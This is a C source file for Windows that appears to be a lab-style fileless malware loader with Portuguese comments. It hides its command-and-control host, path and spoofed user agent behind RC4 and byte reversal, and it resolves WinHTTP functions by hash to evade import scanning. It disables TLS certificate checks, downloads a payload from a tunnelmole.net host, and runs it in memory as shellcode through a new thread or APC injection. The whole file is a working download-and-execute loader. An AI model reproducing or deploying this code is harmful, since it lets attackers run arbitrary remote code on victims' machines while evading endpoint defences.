#include <windows.h>
#include <winhttp.h>
#include <stdio.h>


DWORD fnv1a_hash(const char* str) {
    const DWORD fnv_prime = 16777619u;
    DWORD hash = 2166136261u;
    while (str && *str) {
        hash ^= (BYTE)(*str++);
        hash *= fnv_prime;
    }
    return hash;
}

FARPROC resolve_proc_by_hash(HMODULE module, DWORD target_hash) {
    if (!module) {
        return NULL;
    }

    BYTE* base = (BYTE*)module;
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        return NULL;
    }

    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) {
        return NULL;
    }

    DWORD export_rva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    if (!export_rva) {
        return NULL;
    }

    PIMAGE_EXPORT_DIRECTORY exports = (PIMAGE_EXPORT_DIRECTORY)(base + export_rva);
    DWORD* names = (DWORD*)(base + exports->AddressOfNames);
    WORD* ordinals = (WORD*)(base + exports->AddressOfNameOrdinals);
    DWORD* functions = (DWORD*)(base + exports->AddressOfFunctions);

    for (DWORD i = 0; i < exports->NumberOfNames; i++) {
        const char* func_name = (const char*)(base + names[i]);
        if (fnv1a_hash(func_name) == target_hash) {
            DWORD func_rva = functions[ordinals[i]];
            return (FARPROC)(base + func_rva);
        }
    }

    return NULL;
}

wchar_t* to_wide(const char* input) {
    int needed = MultiByteToWideChar(CP_UTF8, 0, input, -1, NULL, 0);
    if (needed <= 0) {
        return NULL;
    }
    wchar_t* output = (wchar_t*)LocalAlloc(LPTR, needed * sizeof(wchar_t));
    if (!output) {
        return NULL;
    }
    if (!MultiByteToWideChar(CP_UTF8, 0, input, -1, output, needed)) {
        LocalFree(output);
        return NULL;
    }
    return output;
}

void unswizzle(BYTE* data, size_t len) {
    for (size_t i = 0; i < len / 2; i++) {
        BYTE tmp = data[i];
        data[i] = data[len - 1 - i];
        data[len - 1 - i] = tmp;
    }
}

// Minimal RC4 implementation (KSA + PRGA)
void rc4_crypt(BYTE* data, size_t len, const BYTE* key, size_t key_len) {
    BYTE sbox[256];
    for (int i = 0; i < 256; i++) {
        sbox[i] = (BYTE)i;
    }

    BYTE j = 0;
    for (int i = 0; i < 256; i++) {
        j = (BYTE)(j + sbox[i] + key[i % key_len]);
        BYTE tmp = sbox[i];
        sbox[i] = sbox[j];
        sbox[j] = tmp;
    }

    BYTE i = 0;
    j = 0;
    for (size_t idx = 0; idx < len; idx++) {
        i = (BYTE)(i + 1);
        j = (BYTE)(j + sbox[i]);
        BYTE tmp = sbox[i];
        sbox[i] = sbox[j];
        sbox[j] = tmp;
        BYTE k = sbox[(sbox[i] + sbox[j]) & 0xFF];
        data[idx] ^= k;
    }
}

// Build RC4 key
void derive_rc4_key(BYTE* out_key, size_t key_len) {

    const BYTE masked_key[] = {
        't' ^ 0xA5, 'e' ^ 0xA5, 'l' ^ 0xA5, 'e' ^ 0xA5,
        'm' ^ 0xA5, 'e' ^ 0xA5, 't' ^ 0xA5, 'r' ^ 0xA5,
        'y' ^ 0xA5, '-' ^ 0xA5, 'r' ^ 0xA5, 'c' ^ 0xA5,
        '4' ^ 0xA5, '-' ^ 0xA5, 'k' ^ 0xA5, 'e' ^ 0xA5,
        'y' ^ 0xA5
    };

    if (key_len > sizeof(masked_key)) {
        key_len = sizeof(masked_key);
    }

    for (size_t i = 0; i < key_len; i++) {
        out_key[i] = masked_key[i] ^ 0xA5;
    }
}

// Combined deobfuscation: reverse bytes + RC4 decrypt
BOOL decode_payload(BYTE* data, size_t len) {
    if (!data || len == 0) {
        return FALSE;
    }

    unswizzle(data, len);

    BYTE rc4_key[17] = {0};
    derive_rc4_key(rc4_key, sizeof(rc4_key));
    rc4_crypt(data, len, rc4_key, sizeof(rc4_key));
    SecureZeroMemory(rc4_key, sizeof(rc4_key));

    return data[len - 1] == '\0';
}

BOOL execute_shellcode(char* buffer, DWORD payload_size) {
    if (!buffer || payload_size == 0) {
        return FALSE;
    }

    DWORD oldProtect = 0;
    if (!VirtualProtect(buffer, payload_size, PAGE_EXECUTE_READ, &oldProtect)) {
        printf("[-] VirtualProtect falhou ao aplicar PAGE_EXECUTE_READ (%lu)\n", GetLastError());
        return FALSE;
    }

    BOOL executed = FALSE;
    HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)buffer, NULL, 0, NULL);
    if (hThread) {
        WaitForSingleObject(hThread, INFINITE);
        CloseHandle(hThread);
        executed = TRUE;
    } else {
        printf("[!] CreateThread falhou (%lu). Tentando APC injection...\n", GetLastError());
        if (QueueUserAPC((PAPCFUNC)buffer, GetCurrentThread(), 0) != 0) {
            // Entrar em estado alertable para acionar o APC
            SleepEx(0, TRUE);
            executed = TRUE;
        }
    }

    DWORD tmpProtect;
    VirtualProtect(buffer, payload_size, oldProtect, &tmpProtect);
    return executed;
}

int main() {
    // RC4 + scramble obfuscation (RC4 ciphertext reverso, key derivda na runtime)
    BYTE url_host[] = {
        0xE1, 0xFD, 0x12, 0xC3, 0x32, 0x32, 0xAB, 0x3B, 0x34, 0x2B, 0xE4, 0x37,
        0x58, 0x63, 0xEC, 0x51, 0x1D, 0x5B, 0x7A, 0x98, 0x1C, 0xF6, 0xF5, 0x6E,
        0xF0, 0x0F, 0xCC, 0x8B, 0xC8, 0x22, 0x3A, 0x19, 0xDB, 0x46, 0xFE, 0xD4,
        0x1A, 0xFD, 0x63
    }; // "kbvnpe-ip-45-94-211-211.tunnelmole.net"
    BYTE url_path[] = { 0x0F, 0x3E, 0x08, 0x82, 0x0D, 0xFA, 0xC9, 0x09, 0xEB, 0x27 }; // "/test.txt"
    BYTE user_agent[] = {
        0x98, 0x4F, 0x02, 0x5A, 0x79, 0x9A, 0x64, 0x97, 0x86, 0x2C, 0xB0, 0x46,
        0x98, 0xCC, 0xBF, 0x22, 0x3E, 0x16, 0x99, 0x50, 0xE1, 0xC8, 0x0F, 0xF6,
        0x45
    }; // "Microsoft-CryptoAPI/10.0"

    if (!decode_payload(url_host, sizeof(url_host)) ||
        !decode_payload(url_path, sizeof(url_path)) ||
        !decode_payload(user_agent, sizeof(user_agent))) {
        printf("[-] Falha ao deobfuscar strings.\n");
        return 1;
    }

    wchar_t* host_w = to_wide((char*)url_host);
    wchar_t* path_w = to_wide((char*)url_path);
    wchar_t* ua_w   = to_wide((char*)user_agent);
    if (!host_w || !path_w || !ua_w) {
        printf("[-] Falha ao converter strings para wide.\n");
        if (host_w) LocalFree(host_w);
        if (path_w) LocalFree(path_w);
        if (ua_w) LocalFree(ua_w);
        return 1;
    }

    HMODULE hWinHttp = LoadLibraryA("winhttp.dll");
    if (!hWinHttp) {
        printf("[-] Nao foi possivel carregar winhttp.dll (%lu)\n", GetLastError());
        LocalFree(host_w);
        LocalFree(path_w);
        LocalFree(ua_w);
        return 1;
    }


    HINTERNET (WINAPI *pWinHttpOpen)(LPCWSTR, DWORD, LPCWSTR, LPCWSTR, DWORD) =
        (HINTERNET (WINAPI *)(LPCWSTR, DWORD, LPCWSTR, LPCWSTR, DWORD)) resolve_proc_by_hash(hWinHttp, 0xAebc83a5);
    HINTERNET (WINAPI *pWinHttpConnect)(HINTERNET, LPCWSTR, INTERNET_PORT, DWORD) =
        (HINTERNET (WINAPI *)(HINTERNET, LPCWSTR, INTERNET_PORT, DWORD)) resolve_proc_by_hash(hWinHttp, 0xB0B51a4d);
    HINTERNET (WINAPI *pWinHttpOpenRequest)(HINTERNET, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR*, DWORD) =
        (HINTERNET (WINAPI *)(HINTERNET, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR*, DWORD)) resolve_proc_by_hash(hWinHttp, 0x1552Df72);
    BOOL (WINAPI *pWinHttpSendRequest)(HINTERNET, LPCWSTR, DWORD, LPVOID, DWORD, DWORD, DWORD_PTR) =
        (BOOL (WINAPI *)(HINTERNET, LPCWSTR, DWORD, LPVOID, DWORD, DWORD, DWORD_PTR)) resolve_proc_by_hash(hWinHttp, 0xE0cfb564);
    BOOL (WINAPI *pWinHttpReceiveResponse)(HINTERNET, LPVOID) =
        (BOOL (WINAPI *)(HINTERNET, LPVOID)) resolve_proc_by_hash(hWinHttp, 0xEc3c8021);
    BOOL (WINAPI *pWinHttpQueryDataAvailable)(HINTERNET, LPDWORD) =
        (BOOL (WINAPI *)(HINTERNET, LPDWORD)) resolve_proc_by_hash(hWinHttp, 0x26088Ae6);
    BOOL (WINAPI *pWinHttpReadData)(HINTERNET, LPVOID, DWORD, LPDWORD) =
        (BOOL (WINAPI *)(HINTERNET, LPVOID, DWORD, LPDWORD)) resolve_proc_by_hash(hWinHttp, 0x943A5129);
    BOOL (WINAPI *pWinHttpAddRequestHeaders)(HINTERNET, LPCWSTR, DWORD, DWORD) =
        (BOOL (WINAPI *)(HINTERNET, LPCWSTR, DWORD, DWORD)) resolve_proc_by_hash(hWinHttp, 0x6F2e80d5);
    BOOL (WINAPI *pWinHttpSetOption)(HINTERNET, DWORD, LPVOID, DWORD) =
        (BOOL (WINAPI *)(HINTERNET, DWORD, LPVOID, DWORD)) resolve_proc_by_hash(hWinHttp, 0xA64F42fa); // ← ADICIONADO
    BOOL (WINAPI *pWinHttpCloseHandle)(HINTERNET) =
        (BOOL (WINAPI *)(HINTERNET)) resolve_proc_by_hash(hWinHttp, 0xD2053A99);

    if (!pWinHttpOpen || !pWinHttpConnect || !pWinHttpOpenRequest ||
        !pWinHttpSendRequest || !pWinHttpReceiveResponse ||
        !pWinHttpQueryDataAvailable || !pWinHttpReadData ||
        !pWinHttpAddRequestHeaders || !pWinHttpSetOption || !pWinHttpCloseHandle) { // ← inclui pWinHttpSetOption
        printf("[-] Falha ao resolver APIs WinHTTP.\n");
        LocalFree(host_w);
        LocalFree(path_w);
        LocalFree(ua_w);
        FreeLibrary(hWinHttp);
        return 2;
    }

    HINTERNET hSession = pWinHttpOpen(
        (LPCWSTR)L"FilelessLab/1.0",
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
        WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS,
        0
    );
    if (!hSession) {
        printf("[-] WinHttpOpen falhou (%lu)\n", GetLastError());
        LocalFree(host_w);
        LocalFree(path_w);
        LocalFree(ua_w);
        FreeLibrary(hWinHttp);
        return 3;
    }

    HINTERNET hConnect = pWinHttpConnect(hSession, host_w, INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!hConnect) {
        printf("[-] WinHttpConnect falhou (%lu)\n", GetLastError());
        pWinHttpCloseHandle(hSession);
        LocalFree(host_w);
        LocalFree(path_w);
        LocalFree(ua_w);
        FreeLibrary(hWinHttp);
        return 4;
    }

    HINTERNET hRequest = pWinHttpOpenRequest(
        hConnect,
        (LPCWSTR)L"GET",
        path_w,
        NULL,
        WINHTTP_NO_REFERER,
        NULL,
        WINHTTP_FLAG_SECURE  // ESSENCIAL PARA HTTPS
    );
    if (!hRequest) {
        printf("[-] WinHttpOpenRequest falhou (%lu)\n", GetLastError());
        pWinHttpCloseHandle(hConnect);
        pWinHttpCloseHandle(hSession);
        LocalFree(host_w);
        LocalFree(path_w);
        LocalFree(ua_w);
        FreeLibrary(hWinHttp);
        return 5;
    }

    DWORD flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                  SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                  SECURITY_FLAG_IGNORE_CERT_DATE_INVALID;
    pWinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags));

    pWinHttpAddRequestHeaders(
        hRequest,
        ua_w,
        -1,
        WINHTTP_ADDREQ_FLAG_ADD
    );

    if (!pWinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, NULL, 0, 0, 0)) {
        printf("[-] WinHttpSendRequest falhou (%lu)\n", GetLastError());
        pWinHttpCloseHandle(hRequest);
        pWinHttpCloseHandle(hConnect);
        pWinHttpCloseHandle(hSession);
        LocalFree(host_w);
        LocalFree(path_w);
        LocalFree(ua_w);
        FreeLibrary(hWinHttp);
        return 6;
    }

    if (!pWinHttpReceiveResponse(hRequest, NULL)) {
        printf("[-] WinHttpReceiveResponse falhou (%lu)\n", GetLastError());
        pWinHttpCloseHandle(hRequest);
        pWinHttpCloseHandle(hConnect);
        pWinHttpCloseHandle(hSession);
        LocalFree(host_w);
        LocalFree(path_w);
        LocalFree(ua_w);
        FreeLibrary(hWinHttp);
        return 7;
    }

    DWORD totalRead = 0;
    char* buffer = NULL;
    DWORD available = 0;
    DWORD bytesRead = 0;

    if (pWinHttpQueryDataAvailable(hRequest, &available) && available > 0) {
        buffer = (char*)VirtualAlloc(NULL, available + 1, MEM_COMMIT, PAGE_READWRITE);
        if (buffer) {
            if (pWinHttpReadData(hRequest, buffer, available, &bytesRead)) {
                totalRead = bytesRead;
                buffer[totalRead] = '\0'; // Null-terminate
            }
        }
    }

    if (buffer) {
        if (execute_shellcode(buffer, totalRead)) {
            printf("[+] Shellcode executado da memoria com sucesso.\n");
        } else {
            printf("[-] Falha ao executar shellcode.\n");
        }

        VirtualFree(buffer, 0, MEM_RELEASE);
    }

    pWinHttpCloseHandle(hRequest);
    pWinHttpCloseHandle(hConnect);
    pWinHttpCloseHandle(hSession);
    LocalFree(host_w);
    LocalFree(path_w);
    LocalFree(ua_w);
    FreeLibrary(hWinHttp);

    return 0;
}
